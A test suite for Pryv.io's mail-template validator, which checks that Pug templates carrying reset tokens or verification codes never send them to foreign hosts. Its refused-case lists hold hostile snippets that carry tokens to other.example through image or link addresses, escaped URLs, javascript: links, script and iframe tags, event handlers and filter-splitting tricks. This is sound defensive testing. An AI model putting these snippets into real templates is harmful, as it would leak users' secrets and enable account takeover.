/**
 * @license
 * Copyright (C) Pryv https://pryv.com
 * This file is part of Pryv.io and released under BSD-Clause-3 License
 * Refer to LICENSE file
 */

import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const assert = require('node:assert');

require('test-helpers/src/api-server-tests-config.ts');

const { validateMailTemplate, pugSourceProblems } = require('../src/templateValidator.ts');
const { isSecretName, isAllowedHost } = require('../src/templateSecrets.ts');
const { readTemplatesDir, SHIPPED_TEMPLATES_DIR } = require('../src/templateSet.ts');
const { createEmailTemplatesDelivery } = require('../src/emailTemplatesDelivery.ts');

const LINK_HOSTS = ['account.example.com', '.pryv.example'];
const check = (pug, part = 'html') => validateMailTemplate({ type: 'reset-password', lang: 'en', part, pug }, { linkHosts: LINK_HOSTS });
const bodyWith = (extra) => extra + '\np\n  code #{RESET_TOKEN}';

/** One case each: what moves a secret to another host, or gets it near one. */
const REFUSED = {
  'a secret as an image address': 'img(src=RESET_LINK)',
  'a secret as the query of a literal link': 'a(href="https://account.example.com/?t=") #{RESET_TOKEN}x',
  'a raw HTML line': '<a href="https://other.example/r?t=#{RESET_TOKEN}">x</a>',
  'a raw tag in a text line': '| <img src="//other.example/p.gif?t=#{RESET_TOKEN}">',
  'a raw tag in a text block': 'p.\n  Hi\n  <img src="//other.example/p.gif?t=#{RESET_TOKEN}">',
  'a secret glued to an address': 'p https://other.example/r?t=#{RESET_TOKEN}',
  'a secret glued to a bare host': 'p other.example/#{VERIFY_CODE}',
  'a secret followed by a host': 'p #{RESET_TOKEN}.other.example',
  'a secret followed by an address sign': 'p #{VERIFY_CODE}@other.example',
  'a secret glued to another variable': 'p #{RESET_URL}#{RESET_TOKEN}',
  'a secret followed by another variable': 'p #{RESET_TOKEN}#{USERNAME}',
  'a secret followed by another one': 'p #{RESET_TOKEN} #{VERIFY_CODE}#{USERNAME}',
  'a secret followed by punctuation then a host': 'p #{RESET_TOKEN}.\n  b other.example',
  'a secret printed in a branch, followed by a host': 'p\n  if USERNAME\n    = RESET_TOKEN\n  = ".other.example"',
  'a secret glued across an inline tag': 'p\n  | https://other.example/?t=\n  b #{RESET_TOKEN}',
  'a secret glued before an inline tag': 'p\n  b #{RESET_TOKEN}\n  | .other.example',
  'a secret glued by buffered output': 'p\n  | https://other.example/?t=\n  = RESET_TOKEN',
  'a secret glued to a literal output': 'p\n  = "https://other.example/?t="\n  = RESET_TOKEN',
  'a secret glued when a branch is empty': 'p\n  | https://other.example/?t=\n  if USERNAME\n    br\n  = RESET_TOKEN',
  'a secret glued after a branch': 'p\n  if USERNAME\n    | https://other.example/?t=\n  = RESET_TOKEN',
  'a secret glued after a list item (text alternative)': 'ul\n  li https://other.example/?t=\n  | #{RESET_TOKEN}',
  'a secret glued in a preformatted block (text alternative)': 'pre\n  div https://other.example/?t=\n  | #{RESET_TOKEN}',
  'a secret glued after an image': 'p\n  img(src="https://account.example.com/l.png" alt="https://other.example/?t=")\n  | #{RESET_TOKEN}',
  'a form field': 'input(value=RESET_TOKEN)',
  'a form': bodyWith('form(action="https://account.example.com/")'),
  'a button': bodyWith('button x'),
  'a style block': bodyWith('style.\n  p { color: red }'),
  'a video': bodyWith('video x'),
  'a background attribute': 'td(background=RESET_LINK)',
  'a literal background': bodyWith('table(background="https://account.example.com/x.png")'),
  'a source set': bodyWith('img(srcset="https://other.example/x.png 1x")'),
  'a link on another tag': 'div(href=RESET_LINK) x',
  'an image address on another tag': bodyWith('a(src="https://account.example.com/x.png") x'),
  'a secret as a title': 'a(title=RESET_TOKEN)',
  'a token as a link': 'a(href=RESET_TOKEN) x',
  'a token in a dotted path as a link': 'a(href=user.RESET_LINK) x',
  'any variable but a link as an attribute': bodyWith('p(title=USERNAME) x'),
  'an event attribute': bodyWith('p(onclick="x()") x'),
  'a style that loads': bodyWith('p(style="background:url(https://other.example/x)") x'),
  'a style that loads, spaced': bodyWith('p(style="background: URL (x)") x'),
  'an escaped style': bodyWith('p(style="background:u\\72l(https://other.example/x)") x'),
  'an escaped address': bodyWith('a(href="https:\\u002f\\u002fother.example/") x'),
  'a literal link to another host': bodyWith('a(href="https://other.example/") x'),
  'a literal link to another host through credentials': bodyWith('a(href="https://account.example.com@other.example/") x'),
  'a host that only ends like an allowed one': bodyWith('a(href="https://notpryv.example/") x'),
  'a protocol-relative link': bodyWith('a(href="//account.example.com/") x'),
  'a javascript link': bodyWith('a(href="javascript:x()") x'),
  'a literal image on another host': bodyWith('img(src="https://other.example/l.png")'),
  'an inline image': bodyWith('img(src="data:image/png;base64,AA")'),
  'a comment with markup': bodyWith('// x --><img src="https://other.example/'),
  'a doctype with markup': bodyWith('doctype html><img src="https://other.example/?t='),
  'a secret through a condition only, with raw HTML': 'if RESET_TOKEN\n  | <b>x</b>'
};

describe('[MTPP] where a mail template may print a secret', () => {
  it('[MTPA1] every shipped template is allowed, the ones that print a secret are known, no subject prints one', async () => {
    const secretTypes = new Set();
    for (const row of await readTemplatesDir(SHIPPED_TEMPLATES_DIR)) {
      const { ok, problems, secretLocals, hosts, warnings } = validateMailTemplate(row);
      assert.ok(ok, `${row.type}/${row.lang}/${row.part}: ${problems.join('; ')}`);
      assert.deepStrictEqual([hosts, warnings], [[], []]);
      if (secretLocals.length > 0) {
        secretTypes.add(row.type);
        assert.strictEqual(row.part, 'html');
      }
    }
    assert.deepStrictEqual([...secretTypes].sort(),
      ['account-transfer-claim', 'account-transfer-named', 'email-challenge', 'reset-password', 'verify-email', 'welcome-email']);
  });

  it('[MTPA2] the name of a variable tells whether it carries a secret', () => {
    for (const name of ['RESET_TOKEN', 'RESET_LINK', 'VERIFY_TOKEN', 'VERIFY_LINK', 'VERIFY_CODE', 'CODE', 'CLAIM_LINK', 'DECLINE_LINK', 'A_SECRET', 'A_KEY']) {
      assert.ok(isSecretName(name), name);
    }
    for (const name of ['RESET_URL', 'VERIFY_URL', 'ACCOUNT_APP_URL', 'EXPORT_URL', 'CODE_MAX_AGE_MINUTES', 'USERNAME', 'EMAIL', 'DECODE', 'LINKS']) {
      assert.ok(!isSecretName(name), name);
    }
    for (const src of ['p #{RESET_TOKEN}', 'p= RESET_TOKEN', 'a(href=RESET_LINK) x', 'if !CODE\n  p x', 'unless CODE\n  p x', 'if A\n  p x\nelse if CODE\n  p y', 'p #{user.RESET_TOKEN}', 'p #[b #{CODE}]']) {
      assert.strictEqual(check(src).secretLocals.length, 1, src);
    }
    assert.deepStrictEqual(check('p #{USERNAME}').secretLocals, []);
    assert.deepStrictEqual(check("p= 'see x.CODE.y'").secretLocals, [], 'a text is not a variable');
  });

  for (const [label, src] of Object.entries(REFUSED)) {
    it(`[MTPR1] refuses: ${label}`, () => {
      const { ok, secretLocals } = check(src);
      assert.ok(secretLocals.length > 0, 'a secret template');
      assert.strictEqual(ok, false, src);
    });
  }

  it('[MTPR2] refuses a secret in the subject', () => {
    for (const src of ['| Code #{CODE}', '= RESET_TOKEN', 'if VERIFY_CODE\n  | x']) assert.strictEqual(check(src, 'subject').ok, false, src);
    assert.strictEqual(check('| Hi #{USERNAME}', 'subject').ok, true);
  });

  const ACCEPTED = {
    'a link': 'a(href=RESET_LINK target="_blank" rel="noopener") Reset',
    'a link and its text': 'p\n  | To accept:\n  |\n  a(href=CLAIM_LINK) #{CLAIM_LINK}',
    'a text line': 'p\n  | copy this address:\n  br\n  | #{RESET_LINK}',
    'a code': 'code(style="font-size: 1.5em") #{VERIFY_CODE}',
    'closing punctuation': 'p Code: #{CODE}.',
    'closing punctuation and more text': 'p Enter #{CODE}, then continue (or #[b #{CODE} again]).',
    'a condition': 'if VERIFY_CODE\n  p #{VERIFY_CODE}\nelse\n  p none',
    'a plain address variable as a link': 'p\n  a(href=VERIFY_URL) #{VERIFY_URL}\n  |\n  | and #{VERIFY_TOKEN}',
    'a link to an allowed host': bodyWith('a(href="https://account.example.com/help") x'),
    'a link to the platform domain': bodyWith('a(href="https://reg.pryv.example/help") x'),
    'an image on an allowed host': bodyWith('img(src="https://account.example.com/logo.png" alt="logo" width="40")'),
    'an attached image': bodyWith('img(src="cid:logo")'),
    'a mail address': bodyWith('a(href="mailto:help@other.example") x'),
    'a layout': 'doctype html\n//- note\nhtml(lang="en")\n  head\n    title Hi\n  body\n    table(width="100%" cellpadding="0")\n      tr\n        td Your code:\n        td(style="padding:4px" bgcolor="#fff") #{CODE}'
  };
  for (const [label, src] of Object.entries(ACCEPTED)) {
    it(`[MTPA3] accepts: ${label}`, () => {
      const { ok, problems } = check(src);
      assert.ok(ok, problems.join('; '));
    });
  }

  it('[MTPA4] the host rule holds for secret templates only, with the hosts given', () => {
    const other = 'a(href="https://other.example/") x';
    assert.strictEqual(check(other).ok, true, 'no secret: free links');
    assert.deepStrictEqual(check(other).hosts, ['other.example']);
    assert.strictEqual(check(bodyWith(other)).ok, false);
    assert.strictEqual(validateMailTemplate({ type: 't', lang: 'en', part: 'html', pug: bodyWith(other) }, { linkHosts: ['other.example'] }).ok, true);
    assert.strictEqual(validateMailTemplate({ type: 't', lang: 'en', part: 'html', pug: bodyWith(other) }).ok, false, 'no host without the option');
    assert.ok(isAllowedHost('pryv.example', LINK_HOSTS) && isAllowedHost('a.b.pryv.example', LINK_HOSTS));
    assert.ok(!isAllowedHost('x.account.example.com', LINK_HOSTS) && !isAllowedHost('xpryv.example', LINK_HOSTS));
  });

  it('[MTPA5] an address of another host in the text of a secret template is reported, not refused', () => {
    const { ok, warnings, hosts } = check(bodyWith('p See https://other.example/help and https://account.example.com/x'));
    assert.strictEqual(ok, true);
    assert.strictEqual(warnings.length, 1);
    assert.match(warnings[0], /other\.example/);
    assert.deepStrictEqual(hosts, ['account.example.com', 'other.example']);
    assert.deepStrictEqual(check('p See https://other.example/help').warnings, [], 'no secret: nothing to report');
  });

  it('[MTPR3] in any template, the refused tags are also refused as raw HTML', () => {
    for (const src of ['<link rel="stylesheet" href="https://other.example/x.css">', '<script>x</script>', '<iframe src="x"></iframe>', '<FORM action="x">',
      '| text <form action="x">', '| text <link href="x">', 'p.\n  <script src="x">', '| </base>', '| <img src="x"><meta http-equiv="refresh">',
      '| <scr#{NAME}ipt src="x">', '| <#{NAME}', '| <scr\nif NAME\n  | x\nelse\n  | ipt>', 'form(action="x")', 'doctype html><script>', '// --><script>']) {
      assert.ok(pugSourceProblems(src).length > 0, src);
    }
    for (const src of ['p(onclick="x()") x', 'p(ONLOAD="x") x', '| <b onclick="x">', '<img src="x"\n  onerror="x">', '| <img/onerror="x">']) {
      assert.ok(pugSourceProblems(src).length > 0, src);
    }
    for (const src of ['| a <b>bold</b> word', '<table><tr><td>x</td></tr></table>', '| turn on = yes', '| <b>one</b> only = 1', '<!--[if mso]>\n<p>x</p>\n<![endif]-->', '| <table\n| width="1"><tr>', '| 1 < #{N}']) {
      assert.deepStrictEqual(pugSourceProblems(src), [], src);
    }
  });

  it('[MTPR4] a refused template is never rendered with the secret; the shipped one is', async () => {
    const SECRET = 'S3CR3TVALUE';
    const locals = { RESET_TOKEN: SECRET, RESET_LINK: 'https://account.example.com/reset?resetToken=' + SECRET, VERIFY_CODE: SECRET, USERNAME: 'ada', RESET_URL: 'https://account.example.com/reset' };
    let pug;
    const delivery = await createEmailTemplatesDelivery({
      getAllMailTemplates: async () => [
        { type: 'reset-password', lang: 'en', part: 'subject', pug: '| Stored' },
        { type: 'reset-password', lang: 'en', part: 'html', pug }
      ],
      smtp: { jsonTransport: true },
      from: 'test@example.com',
      rules: () => ({ linkHosts: LINK_HOSTS })
    });
    try {
      for (const [label, src] of Object.entries(REFUSED)) {
        pug = src;
        await delivery.refresh();
        const m = JSON.parse((await delivery.send({ message: { to: 'ada@example.com' }, template: 'reset-password/en', locals })).message);
        assert.strictEqual(m.subject, 'Password reset', label);
        assert.ok(m.html.includes(locals.RESET_LINK), label + ': the mail is still useful');
        assert.ok(!/other\.example/.test(m.html + m.text), label);
      }
      for (const [label, src] of Object.entries(ACCEPTED)) {
        pug = src;
        await delivery.refresh();
        const m = JSON.parse((await delivery.send({ message: { to: 'ada@example.com' }, template: 'reset-password/en', locals: { ...locals, CODE: SECRET, VERIFY_TOKEN: SECRET, CLAIM_LINK: locals.RESET_LINK } })).message);
        assert.strictEqual(m.subject, 'Stored', label);
        // In both renderings, the secret is a word of its own or the genuine link.
        for (const body of [m.html.replace(/<[^>]*>/g, (t) => (/^<\/?(p|div|br|td|tr|table|code|body|html)\b/.test(t) ? ' ' : '')), m.text]) {
          for (const word of body.split(/[\s[\]()]+/).filter((w) => w.includes(SECRET))) {
            assert.ok(/^(S3CR3TVALUE|https:\/\/account\.example\.com\/reset\?resetToken=S3CR3TVALUE)[.,]?$/.test(word), label + ': ' + word);
          }
        }
      }
    } finally {
      await delivery.close();
    }
  });
});
